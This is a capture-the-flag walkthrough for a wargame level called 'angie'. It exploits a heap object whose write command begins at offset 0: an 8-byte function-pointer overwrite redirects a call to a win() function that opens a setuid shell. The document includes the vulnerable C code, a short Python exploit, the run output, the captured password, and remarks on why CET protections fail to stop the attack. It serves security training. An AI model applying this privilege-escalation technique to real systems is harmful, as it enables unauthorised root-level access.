# OverRide - level05 (angie) Walkthrough

> 64-bit **direct function-pointer overwrite** — the write primitive starts at offset 0 of the
> object, i.e. right on the function pointer. No overflow, no leak beyond the one printed.
> **Result (level06 password): `p68rr34sffxhpmhx66ata31keosik24d`**

level04 overflowed *into the next object's* function pointer. level05 is even more direct: the
"write" command writes from the **start** of the object, so it overwrites *this* object's own
function pointer. 8 bytes is the whole exploit.

---

## 0. Goal

`angie` is setuid `flag05`; `main()` calls `setreuid(geteuid(), geteuid())`, so a shell runs as
`flag05` and reads the next password:

```
$ cat /home/flag05/.pass
p68rr34sffxhpmhx66ata31keosik24d
```

Gift, as usual:

```c
static void win(void) { system("/bin/sh"); }
...
printf("[ANGIE] kernel @ %p\n", (void *)win);   // win()'s runtime address
```

---

## 1. Recon

### 1-1. Protections

```
PIE: enabled   Canary: yes   NX: yes   RELRO: Full   SHSTK/IBT: enabled (CET)
```

Irrelevant here: no stack overflow (canary/RELRO), and the hijack is a **forward-edge** indirect
call, not a `ret`, so the shadow stack never looks at it. IBT only requires the call target to
begin with `endbr64` — `win()` does.

### 1-2. The object and the commands (`angie.c`)

```c
typedef struct signal_s {
    void (*process)(struct signal_s *);   // offset 0  <-- the target
    char data[40];                         // offset 8
} signal_t;                                // sizeof == 48

capture(i)        : signals[i] = malloc(48); signals[i]->process = default_process
write_signal(i)   : n = rd_long(); if (n > sizeof(signal_t)) n = sizeof(signal_t);
                    read(fd, signals[i], n);     // ★ writes from OFFSET 0 (the pointer!)
process_signal(i) : signals[i]->process(signals[i]);   // indirect call
release(i)        : free(signals[i]);          // (note: does not NULL -> UAF, but unused here)
```

### 1-3. The bug

Compare with level04, where the write targeted `gallery[i]->title` (offset 8, *after* the
pointer). Here it targets `signals[i]` itself — **offset 0** — so the very first 8 bytes we write
land on `process`. The length clamp (`n ≤ 48`) stops an overflow, but we don't need one: 8 bytes
already own the function pointer.

---

## 2. The exploit

```python
win = leak_from("kernel @ ")    # printed win() address -> used verbatim

capture(0)                      # signals[0] = malloc(48), process = default_process
write(0, p64(win))              # read() writes 8 bytes at offset 0 -> process = win
process(0)                      # signals[0]->process(signals[0]) -> win() -> shell
```

Three commands. No base arithmetic, no adjacency math, no tcache.

---

## 3. Scripting gotcha (same as level03/04)

After sending the slot for `process`, `rd_long()`'s `read(fd, buf, 31)` can swallow `"0\n"` plus
the start of the next thing you send, truncating the shell command. A short `sleep` after firing
`process` fixes it.

---

## 4. Result

```
$ python3 exploit.py
[+] win() = 0x59114912c2c9
uid=1017(flag05) gid=1008(level05) groups=1008(level05),1001(levelgroup)
FLAG05:
p68rr34sffxhpmhx66ata31keosik24d
```

**level06 password: `p68rr34sffxhpmhx66ata31keosik24d`**  (verified: logs in as `level06`).

---

## 5. One-line summary (for review)

```
write primitive starts at offset 0 (write_signal reads into signals[i], not into ->data)
  └─ capture(0)
      └─ write(0, p64(win))   -> signals[0]->process = win    (8 bytes, no overflow needed)
          └─ process(0) -> signals[0]->process(...) == win() -> system("/bin/sh")
              └─ setreuid in main() => shell is flag05 => read /home/flag05/.pass
```

**Takeaways**
- Always check *where* a write primitive starts. The same "object with a function pointer" shape
  as level04, but the write at **offset 0** turns a would-be overflow into a one-shot pointer
  overwrite.
- A length clamp that prevents overflow does nothing when the sensitive field is *inside* the
  allowed range.
- CET/IBT is again satisfied by calling a real function (`win`), and the shadow stack is
  irrelevant for a forward-edge call.
